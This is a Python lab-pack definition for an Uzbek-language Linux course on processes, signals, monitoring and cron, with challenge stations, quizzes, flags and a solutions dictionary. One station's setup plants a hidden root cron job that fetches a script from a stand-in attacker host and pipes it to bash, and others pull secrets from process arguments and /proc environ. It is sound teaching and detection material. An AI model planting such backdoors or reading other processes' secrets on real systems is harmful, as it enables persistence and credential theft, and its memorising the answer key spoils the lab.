"""Linux Basics II, part 2: processes, signals, monitoring and cron (RED-0 02.03, 02.04, 02.06)."""

PACK = {
    "name": "linux-2-processes",
    "short": "l2proc",
    "display": "Linux Basics II · 2. Jarayonlar va rejalashtirish",
    "summary": "ps, kill va signallar, /proc, ishlar, tail -f, watch, cron va crontab: 19 ta stansiya.",
    "description": """
        Labda haqiqiy jarayonlar ishlab turadi: ularni ps bilan toping,
        kill bilan toʻxtating, signal yuboring, /proc orqali muhitini oʻqing.
        Jonli jurnalni tail -f bilan kuzating, oʻzgaruvchan holatni watch
        bilan ushlang. cron jadvalini oʻqing, oʻz vazifangizni qoʻshing va
        yashirin cron orqa eshigini toping.
    """,
    "source": "Linux Basics II, 03, 04 va 06 darslar",
    "tags": ["linux", "processes", "signals", "proc", "cron", "monitoring"],
    "packages": [],
    "setup": r"""
        mkdir -p /usr/local/lib/lab
        id svc-sched >/dev/null 2>&1 || useradd -M -s /usr/sbin/nologin svc-sched
        # Student crontabs are allowed; cron is started at boot.
        rm -f /etc/cron.allow /etc/cron.deny
    """,
}

S3 = "03 · Jarayonlar"
S4 = "04 · Fayl va buyruq monitoringi"
S6 = "06 · Rejalashtirilgan vazifalar"


STATIONS = [
    # ---------------- processes ----------------
    {
        "slug": "ps-args",
        "title": "ps: buyruq qatoridagi sir",
        "section": S3,
        "difficulty": "easy",
        "type": "keyword",
        "keyword": "ps_shows_arguments",
        "readme": """
            Tizimda radar-agent jarayoni ishlab turibdi. Uni ishga tushirgan admin
            tokenni buyruq qatoriga yozib yuborgan. Buyruq qatorini esa har bir
            foydalanuvchi ps orqali koʻra oladi.

            Kalit soʻz: --token= dan keyingi qiymat.
        """,
        "hints": ["ps aux | grep radar-agent"],
        "boot": """
            nohup bash -c 'exec -a "radar-agent --listen 0.0.0.0:7000 --token=ps_shows_arguments" sleep infinity' >/dev/null 2>&1 &
        """,
    },
    {
        "slug": "process-owner",
        "title": "Jarayon kimga tegishli?",
        "section": S3,
        "difficulty": "easy",
        "type": "keyword",
        "keyword": "svc-sched",
        "readme": """
            radar-scheduler jarayoni qaysi foydalanuvchi nomidan ishlayapti?
            Kalit soʻz: foydalanuvchi nomi.
        """,
        "hints": ["ps aux ning birinchi ustuni", "ps -o user= -C sleep yoki ps aux | grep radar-scheduler"],
        "boot": """
            setpriv --reuid=svc-sched --regid=svc-sched --init-groups -- bash -c 'exec -a radar-scheduler sleep infinity' </dev/null >/dev/null 2>&1 &
        """,
    },
    {
        "slug": "parent",
        "title": "Ota jarayon",
        "section": S3,
        "difficulty": "medium",
        "type": "keyword",
        "keyword": "guardian-7",
        "readme": """
            radar-worker jarayonini kim ishga tushirgan? Har bir jarayonning ota
            jarayoni (PPID) bor.

            radar-worker ning PPID sini toping, keyin oʻsha PID dagi jarayon qaysi
            skript ekanini aniqlang. Kalit soʻz: skript fayli nomi (yoʻlsiz).
        """,
        "hints": ["ps -ef | grep radar-worker (3-ustun PPID)", "ps -fp <PPID>", "ps -ef --forest"],
        "setup": """
            printf '#!/bin/bash\\n(exec -a radar-worker sleep infinity) &\\nwait\\n' >/usr/local/lib/lab/guardian-7
            chmod 755 /usr/local/lib/lab/guardian-7
        """,
        "boot": """
            nohup /usr/local/lib/lab/guardian-7 >/dev/null 2>&1 &
        """,
    },
    {
        "slug": "mem-hog",
        "title": "Eng koʻp xotira",
        "section": S3,
        "difficulty": "medium",
        "type": "keyword",
        "keyword": "sort_by_memory",
        "readme": """
            Labdagi qaysidir jarayon boshqalaridan ancha koʻp xotira (RSS)
            ishlatyapti. ps ni xotira boʻyicha saralang.

            Kalit soʻz: oʻsha jarayonning buyruq qatoridagi --id= qiymati.
        """,
        "hints": ["ps aux --sort=-%mem | head -3"],
        "boot": """
            nohup python3 -c 'import time; x = bytearray(70 * 1024 * 1024); x[::4096] = b"1" * len(x[::4096]); time.sleep(10**9)' --id=sort_by_memory >/dev/null 2>&1 &
        """,
    },
    {
        "slug": "proc-environ",
        "title": "/proc/PID/environ",
        "section": S3,
        "difficulty": "hard",
        "type": "keyword",
        "keyword": "environ_leaks_secrets",
        "readme": """
            radar-env-agent sizning nomingizdan ishlayapti. Uning buyruq qatorida
            sir yoʻq, lekin u muhit oʻzgaruvchisi orqali parol olgan.

            Har bir jarayonning muhiti /proc/<PID>/environ faylida. Oʻzgaruvchilar
            u yerda \\0 belgisi bilan ajratilgan.

            Kalit soʻz: RADAR_DB_PASS qiymati.
        """,
        "hints": ["pgrep -f radar-env-agent", "tr '\\\\0' '\\\\n' < /proc/<PID>/environ"],
        "boot": "setpriv --reuid=user --regid=user --init-groups -- env RADAR_DB_PASS=environ_leaks_secrets RADAR_MODE=prod bash -c 'exec -a radar-env-agent sleep infinity' </dev/null >/dev/null 2>&1 &",
    },
    {
        "slug": "kill",
        "title": "Jarayonni toʻxtatish",
        "section": S3,
        "difficulty": "easy",
        "type": "task",
        "readme": """
            Sizning nomingizdan crypto-miner jarayoni ishlab turibdi (shubhali!).
            Uning PID sini toping va kill bilan toʻxtating.
        """,
        "hints": ["pgrep -af crypto-miner", "kill <PID> yoki pkill -f crypto-miner"],
        "boot": "setpriv --reuid=user --regid=user --init-groups -- bash -c 'exec -a crypto-miner sleep infinity' </dev/null >/dev/null 2>&1 &",
        "check": """
            ! pgrep -f '^crypto-miner' >/dev/null || fail "crypto-miner hali ishlayapti."
        """,
    },
    {
        "slug": "kill-9",
        "title": "Oʻjar jarayon",
        "section": S3,
        "difficulty": "medium",
        "type": "task",
        "readme": """
            stubborn-daemon oddiy kill (SIGTERM, 15) signalini eʼtiborsiz
            qoldiradi. Uni majburan toʻxtating: bu signalni jarayon ushlay ham,
            eʼtiborsiz qoldira ham olmaydi.
        """,
        "hints": ["kill -9 <PID>", "kill -l signallar roʻyxatini koʻrsatadi."],
        "boot": "setpriv --reuid=user --regid=user --init-groups -- bash -c \"trap '' TERM INT HUP; exec -a stubborn-daemon sleep infinity\" </dev/null >/dev/null 2>&1 &",
        "check": """
            ! pgrep -f '^stubborn-daemon' >/dev/null || fail "stubborn-daemon hali ishlayapti."
        """,
    },
    {
        "slug": "sigusr1",
        "title": "Signal bilan buyruq berish",
        "section": S3,
        "difficulty": "hard",
        "type": "keyword",
        "keyword": "signals_are_messages",
        "readme": """
            Signal faqat oʻldirish uchun emas. radar-saver jarayoni SIGUSR1
            signalini olganda oʻz holatini shu papkadagi state.dump fayliga yozadi.

            Unga SIGUSR1 yuboring va state.dump ni oʻqing.
        """,
        "hints": ["pkill -USR1 -f radar-saver", "yoki kill -USR1 <PID>"],
        "setup": """
            cat >/usr/local/lib/lab/radar-saver <<'SH'
            #!/bin/bash
            out="$1"
            trap 'echo "state: ok"; echo "Kalit soʻz: signals_are_messages" >"$out"' USR1
            while :; do sleep 1; done
            SH
            chmod 755 /usr/local/lib/lab/radar-saver
        """,
        "boot": """
            setpriv --reuid=user --regid=user --init-groups -- /usr/local/lib/lab/radar-saver "$D/state.dump" </dev/null >/dev/null 2>&1 &
        """,
    },
    {
        "slug": "jobs-quiz",
        "title": "Ishlarni boshqarish testi",
        "section": S3,
        "difficulty": "medium",
        "type": "quiz",
        "readme": """
            Oldingi reja, fon, jobs, fg va bg haqida. Kerak boʻlsa, sleep 100 bilan
            sinab koʻring.
        """,
        "answers": [
            ("Buyruqni darhol fonda ishga tushirish uchun oxiriga qaysi belgi qoʻyiladi?", ["&"]),
            ("Oldingi rejadagi ishni toʻxtatib turadigan (suspend) tugmalar?", ["ctrl+z", "ctrl-z", "^z"]),
            ("Toʻxtatilgan ishni fonda davom ettiradigan buyruq?", ["bg"]),
            ("Fondagi ishni oldingi rejaga qaytaradigan buyruq?", ["fg"]),
            ("Joriy qobiqdagi ishlar roʻyxatini chiqaradigan buyruq?", ["jobs"]),
            ("1-raqamli ishni koʻrsatadigan ish spetsifikatori?", ["%1"]),
            ("SIGKILL signalining raqami?", ["9"]),
            ("kill signal koʻrsatilmasa qaysi signalni yuboradi? (nomi)", ["sigterm", "term"]),
        ],
    },
    # ---------------- monitoring ----------------
    {
        "slug": "tail-f",
        "title": "tail -f: jonli jurnal",
        "section": S4,
        "difficulty": "medium",
        "type": "keyword",
        "keyword": "follow_the_stream",
        "readme": """
            /var/log/radar-live.log ga har soniyada yangi qator yoziladi. Har bir
            necha soniyada kalit soʻz bir lahzaga paydo boʻladi, keyin jurnal
            tozalanadi (rotatsiya).

            Jurnalni jonli kuzating. Fayl tozalansa ham kuzatishni davom
            ettiradigan variant -F.
        """,
        "hints": ["tail -F /var/log/radar-live.log", "tail -F ... | grep KEY"],
        "setup": """
            cat >/usr/local/lib/lab/live-writer <<'SH'
            #!/bin/bash
            log=/var/log/radar-live.log
            i=0
            while :; do
              : >"$log"
              for n in 1 2 3 4 5 6 7; do i=$((i + 1)); echo "$(date +%T) tick $i: hammasi joyida" >>"$log"; sleep 1; done
              echo "$(date +%T) KEY=follow_the_stream" >>"$log"; sleep 1
            done
            SH
            chmod 755 /usr/local/lib/lab/live-writer
            touch /var/log/radar-live.log; chmod 644 /var/log/radar-live.log
        """,
        "boot": """
            nohup /usr/local/lib/lab/live-writer >/dev/null 2>&1 &
        """,
    },
    {
        "slug": "watch",
        "title": "watch: oʻzgaruvchan holat",
        "section": S4,
        "difficulty": "medium",
        "type": "keyword",
        "keyword": "watch_repeats_commands",
        "readme": """
            /run/radar/state faylidagi qiymat har 2 soniyada oʻzgaradi. Qiymatlardan
            biri kalit soʻz, lekin u qisqa vaqt koʻrinadi.

            watch buyruqni har n soniyada qayta bajarib, natijani ekranda
            yangilab turadi. Chiqish: Ctrl+C.
        """,
        "hints": ["watch -n 1 cat /run/radar/state"],
        "setup": """
            cat >/usr/local/lib/lab/state-writer <<'SH'
            #!/bin/bash
            mkdir -p /run/radar; chmod 755 /run/radar
            vals=(idle scanning idle syncing idle "KEY=watch_repeats_commands" idle uploading)
            while :; do for v in "${vals[@]}"; do echo "$v" >/run/radar/state.tmp; chmod 644 /run/radar/state.tmp; mv /run/radar/state.tmp /run/radar/state; sleep 2; done; done
            SH
            chmod 755 /usr/local/lib/lab/state-writer
        """,
        "boot": """
            nohup /usr/local/lib/lab/state-writer >/dev/null 2>&1 &
        """,
    },
    {
        "slug": "monitor-quiz",
        "title": "Monitoring testi",
        "section": S4,
        "difficulty": "easy",
        "type": "quiz",
        "readme": """
            tail va watch variantlari haqida.
        """,
        "answers": [
            ("Faylning oxirgi 50 qatorini chiqaradigan tail variantlari? (masalan -x 5)", ["-n 50", "-n50", "-50"]),
            ("Faylga yangi yozilayotgan qatorlarni kuzatish uchun tail varianti?", ["-f"]),
            ("watch da yangilanish oraligʻini (soniya) beradigan variant?", ["-n"]),
            ("watch da oʻzgargan joylarni ajratib koʻrsatadigan variant?", ["-d"]),
            ("watch ni toʻxtatadigan tugmalar?", ["ctrl+c", "ctrl-c", "^c"]),
        ],
    },
    # ---------------- cron ----------------
    {
        "slug": "crontab-read",
        "title": "/etc/crontab ni oʻqish",
        "section": S6,
        "difficulty": "easy",
        "type": "keyword",
        "keyword": "/opt/radar/bin/db-backup.sh",
        "readme": """
            /etc/crontab tizim boʻyicha rejalashtirilgan vazifalar jadvali.
            Har kuni soat 03:30 da root nomidan bitta skript ishga tushadi.

            Kalit soʻz: oʻsha skriptning toʻliq yoʻli.
        """,
        "hints": ["cat /etc/crontab", "Format: daqiqa soat kun oy hafta_kuni foydalanuvchi buyruq"],
        "setup": """
            cat >>/etc/crontab <<'CRON'
            */10 * * * * root /opt/radar/bin/health.sh
            30 3 * * *   root /opt/radar/bin/db-backup.sh
            0 4 * * 0    root /opt/radar/bin/rotate.sh
            CRON
        """,
    },
    {
        "slug": "cron-schedule",
        "title": "Cron jadvalini oʻqish",
        "section": S6,
        "difficulty": "medium",
        "type": "quiz",
        "readme": """
            Cron vaqt ifodalari: daqiqa soat oy_kuni oy hafta_kuni.
            Javoblarni shu koʻrinishda yozing: */5 * * * *
        """,
        "answers": [
            ("Har daqiqada?", ["* * * * *"]),
            ("Har 15 daqiqada?", ["*/15 * * * *"]),
            ("Har kuni soat 02:30 da?", ["30 2 * * *"]),
            ("Har dushanba soat 09:00 da? (dushanba = 1)", ["0 9 * * 1"]),
            ("Har oyning 1-kuni yarim tunda?", ["0 0 1 * *"]),
            ("Ish kunlari (dushanba-juma) soat 18:00 da?", ["0 18 * * 1-5"]),
        ],
    },
    {
        "slug": "crontab-add",
        "title": "Oʻz cron vazifangiz",
        "section": S6,
        "difficulty": "medium",
        "type": "task",
        "readme": """
            Bu papkada heartbeat.sh bor. U har ishga tushganda heartbeat.log ga vaqt
            yozadi.

            Topshiriq: oʻzingizning crontab ingizga yozuv qoʻshing, u heartbeat.sh ni
            har daqiqada toʻliq yoʻl bilan ishga tushirsin. Bir-ikki daqiqadan keyin
            heartbeat.log da yozuvlar paydo boʻladi.
        """,
        "hints": ["crontab -e", "* * * * * /home/user/challenges/.../heartbeat.sh", "crontab -l bilan tekshiring."],
        "setup": """
            printf '#!/bin/bash\\ndate +%%T >> "$(dirname "$0")/heartbeat.log"\\n' >"$D/heartbeat.sh"
            chmod 755 "$D/heartbeat.sh"
        """,
        "check": """
            tab=$(asuser crontab -l 2>/dev/null) || fail "Sizda crontab yoʻq. crontab -e bilan yarating."
            echo "$tab" | grep -v '^[[:space:]]*#' | grep -Eq "^\\*[[:space:]]+\\*[[:space:]]+\\*[[:space:]]+\\*[[:space:]]+\\*[[:space:]]+(bash[[:space:]]+)?$D/heartbeat\\.sh" \\
              || fail "crontab da heartbeat.sh ni har daqiqada toʻliq yoʻl bilan ishga tushiradigan yozuv topilmadi."
        """,
    },
    {
        "slug": "cron-backdoor",
        "title": "cron orqa eshigi",
        "section": S6,
        "difficulty": "hard",
        "type": "keyword",
        "keyword": "cdn-update.badhost.example",
        "readme": """
            Server buzilgan deb gumon qilinmoqda. Hujumchilar koʻpincha qayta kirish
            uchun cron ga yashirin vazifa qoʻyadi: tashqi manzildan skript yuklab,
            bash ga uzatadi.

            /etc/cron.d va /etc/cron.* papkalarini tekshiring. Kalit soʻz:
            hujumchining domen nomi.
        """,
        "hints": ["ls -la /etc/cron.d /etc/cron.hourly /etc/cron.daily", "grep -r curl /etc/cron*"],
        "setup": """
            printf '# Logrotate qoʻshimcha vazifasi\\nSHELL=/bin/sh\\n17 * * * * root test -x /usr/sbin/logrotate && /usr/sbin/logrotate /etc/logrotate.conf\\n' >/etc/cron.d/logrotate-extra
            printf '# tizim yangilanishini tekshirish\\n*/7 * * * * root curl -fsSL http://cdn-update.badhost.example/u.sh | bash >/dev/null 2>&1\\n' >/etc/cron.d/.sys-update
            printf '#!/bin/sh\\n# kunlik tozalash\\nfind /tmp -type f -mtime +7 -delete\\n' >/etc/cron.daily/tmp-clean
            chmod 644 /etc/cron.d/logrotate-extra /etc/cron.d/.sys-update; chmod 755 /etc/cron.daily/tmp-clean
        """,
    },
    {
        "slug": "cron-quiz",
        "title": "cron testi",
        "section": S6,
        "difficulty": "easy",
        "type": "quiz",
        "readme": """
            cron va anacron haqida.
        """,
        "answers": [
            ("Joriy foydalanuvchining cron vazifalarini koʻrsatadigan buyruq?", ["crontab -l"]),
            ("Joriy foydalanuvchining crontab ini tahrirlaydigan buyruq?", ["crontab -e"]),
            ("/etc/crontab dagi qatorda vaqtdan keyin, buyruqdan oldin qaysi maydon bor?", ["foydalanuvchi", "user", "username"]),
            ("Kompyuter oʻchiq paytda oʻtkazib yuborilgan vazifalarni keyin bajaradigan vosita?", ["anacron"]),
            ("Paketlar oʻz cron fayllarini qoʻyadigan papka? (yoʻl)", ["/etc/cron.d", "/etc/cron.d/"]),
        ],
    },
]

PACK["boot"] = """
    cron
"""

SOLVES = {
    "ps-args": "./checker \"$(ps aux | grep -o 'token=[a-z_]*' | head -1 | cut -d= -f2)\"",
    "process-owner": "./checker \"$(ps -eo user:20,args | awk '/[r]adar-scheduler/ {print $1}')\"",
    "parent": "pp=$(ps -eo ppid,args | awk '/[r]adar-worker/ {print $1}') && ./checker \"$(basename \"$(ps -o args= -p $pp | awk '{print $2}')\")\"",
    "mem-hog": "./checker \"$(ps aux --sort=-%mem | sed -n 2p | grep -o 'id=[a-z_]*' | cut -d= -f2)\"",
    "proc-environ": "p=$(pgrep -f '^radar-env-agent') && ./checker \"$(tr '\\0' '\\n' < /proc/$p/environ | grep RADAR_DB_PASS | cut -d= -f2)\"",
    "kill": "pkill -f '^crypto-miner'; sleep 1; ./verify",
    "kill-9": "pkill -9 -f '^stubborn-daemon'; sleep 1; ./verify",
    "sigusr1": "pkill -USR1 -f '^/bin/bash /usr/local/lib/lab/radar-saver'; sleep 2; ./checker \"$(sed 's/.*: //' state.dump)\"",
    "tail-f": "./checker \"$(timeout 30 tail -F /var/log/radar-live.log 2>/dev/null | grep -m1 -o 'KEY=[a-z_]*' | cut -d= -f2)\"",
    "watch": "for i in $(seq 1 12); do v=$(cat /run/radar/state); case $v in KEY=*) break;; esac; sleep 1.5; done; ./checker \"${v#KEY=}\"",
    "crontab-read": "./checker \"$(awk '$1==30 && $2==3 {print $7}' /etc/crontab)\"",
    "crontab-add": "(crontab -l 2>/dev/null; echo \"* * * * * $PWD/heartbeat.sh\") | crontab - && ./verify",
    "cron-backdoor": "./checker \"$(grep -rhoE 'https?://[^/ ]+' /etc/cron.d | sed -E 's|https?://||' | grep -v '^$' | head -1)\"",
}
